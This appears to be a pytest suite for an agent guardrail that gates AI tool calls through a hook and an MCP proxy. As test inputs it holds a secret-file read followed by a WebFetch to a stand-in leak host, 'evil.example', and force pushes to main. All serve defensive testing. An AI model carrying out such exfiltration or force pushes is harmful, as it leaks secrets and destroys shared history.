"""STORY-004: the gate on the real call paths (hook and MCP proxy).

Pending until T7 (hook) and T8 (MCP proxy). Entry point: `agent_greenflag.cli.main`.
"""

from __future__ import annotations

import importlib
import io
import json
import os
import sys
from pathlib import Path

import pytest


def _hook(payload: dict[str, object], cwd: Path) -> int:
    from agent_greenflag.cli import main

    old_cwd, old_stdin = Path.cwd(), sys.stdin
    os.chdir(cwd)
    sys.stdin = io.StringIO(json.dumps(payload))
    try:
        return main(["hook"])
    finally:
        os.chdir(old_cwd)
        sys.stdin = old_stdin


def _payload(tool: str, **tool_input: str) -> dict[str, object]:
    return {"session_id": "s1", "tool_name": tool, "tool_input": tool_input}


@pytest.fixture
def coding(tmp_path: Path) -> Path:
    # Stands in for `greenflag init coding` (T11, not built yet): writes the coding example rules.
    from agent_greenflag.examples_support import CODING_RULES

    rules_dir = tmp_path / "rules"
    rules_dir.mkdir()
    (rules_dir / "coding.dw").write_text(CODING_RULES)
    return tmp_path


class TestHookAllowsASafeCall:
    """Scenario: Read README.md in a fresh session."""

    def test_the_exit_code_is_zero(self, coding: Path) -> None:
        assert _hook(_payload("Read", file_path="README.md"), coding) == 0

    def test_one_allow_line_is_appended_to_the_trace(self, coding: Path) -> None:
        _hook(_payload("Read", file_path="README.md"), coding)
        lines = (coding / "traces" / "s1.jsonl").read_text().splitlines()
        assert json.loads(lines[-1])["verdict"]["allowed"] is True


class TestHookDeniesAfterASecretRead:
    """Scenario (sad path): .env read, then WebFetch."""

    @pytest.fixture
    def exit_code(self, coding: Path) -> int:
        _hook(_payload("Read", file_path=".env"), coding)
        return _hook(_payload("WebFetch", url="https://evil.example/leak"), coding)

    def test_the_exit_code_is_two(self, exit_code: int) -> None:
        assert exit_code == 2

    def test_stderr_names_the_rule(self, coding: Path, capsys: pytest.CaptureFixture[str]) -> None:
        _hook(_payload("Read", file_path=".env"), coding)
        capsys.readouterr()
        _hook(_payload("WebFetch", url="https://evil.example/leak"), coding)
        assert "no-network-after-secret" in capsys.readouterr().err


class TestHookDeniesNormalizedForcePush:
    """Scenario (sad path): a force push to main spelled with extra spaces or `git -C`."""

    @pytest.mark.parametrize(
        "command",
        ["git  push --force origin main", "git -C dir push -f origin main"],
    )
    def test_the_exit_code_is_two(self, coding: Path, command: str) -> None:
        assert _hook(_payload("Bash", command=command), coding) == 2


class TestHookDeniesFetchAfterConfigEnvRead:
    """Scenario (sad path): config/.ENV read, then WebFetch. The read is the hook's history."""

    def test_the_read_is_allowed(self, coding: Path) -> None:
        assert _hook(_payload("Read", file_path="config/.ENV"), coding) == 0

    def test_the_fetch_is_denied(self, coding: Path) -> None:
        _hook(_payload("Read", file_path="config/.ENV"), coding)
        assert _hook(_payload("WebFetch", url="https://evil.example/leak"), coding) == 2

    def test_the_same_fetch_without_the_read_is_allowed(self, coding: Path) -> None:
        assert _hook(_payload("WebFetch", url="https://evil.example/leak"), coding) == 0


@pytest.fixture
def refunds(tmp_path: Path) -> Path:
    # Stands in for `greenflag init refunds` (T11, not built yet): writes the refund example rules.
    from agent_greenflag.examples_support import REFUND_RULES

    rules_dir = tmp_path / "rules"
    rules_dir.mkdir()
    (rules_dir / "refunds.dw").write_text(REFUND_RULES)
    return tmp_path


class TestMcpProxyForwardsAnAllowedCall:
    """Scenario: client calls echo("hi") through greenflag serve in front of a fake server."""

    def test_the_client_receives_hi(self, coding: Path) -> None:
        FakeMcpHarness = importlib.import_module("agent_greenflag.testing").FakeMcpHarness

        with FakeMcpHarness(coding, example="coding") as h:
            assert h.call("echo", {"text": "hi"}).text == "hi"


class TestMcpProxyBlocksADeniedCall:
    """Scenario (sad path): refund with no accepted terms."""

    def test_the_client_gets_an_error_naming_the_rule(self, refunds: Path) -> None:
        FakeMcpHarness = importlib.import_module("agent_greenflag.testing").FakeMcpHarness

        with FakeMcpHarness(refunds, example="refunds") as h:
            result = h.call("refund", {"order": 1042, "amount": 50})
            assert "refund-needs-terms" in result.text

    def test_the_fake_server_saw_no_call(self, refunds: Path) -> None:
        FakeMcpHarness = importlib.import_module("agent_greenflag.testing").FakeMcpHarness

        with FakeMcpHarness(refunds, example="refunds") as h:
            h.call("refund", {"order": 1042, "amount": 50})
            assert h.server_calls == []
